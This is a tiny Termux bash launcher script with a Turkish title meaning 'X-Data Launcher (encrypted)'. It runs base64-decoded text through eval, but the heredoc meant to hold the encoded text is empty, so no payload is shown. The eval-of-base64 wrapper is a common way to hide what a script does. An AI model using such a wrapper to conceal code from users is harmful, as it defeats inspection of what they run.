#!/data/data/com.termux/files/usr/bin/bash
# X-Veri Başlatıcı (şifreli)
eval "$(echo "$(cat << 'B64'
B64
)" | base64 -d)"
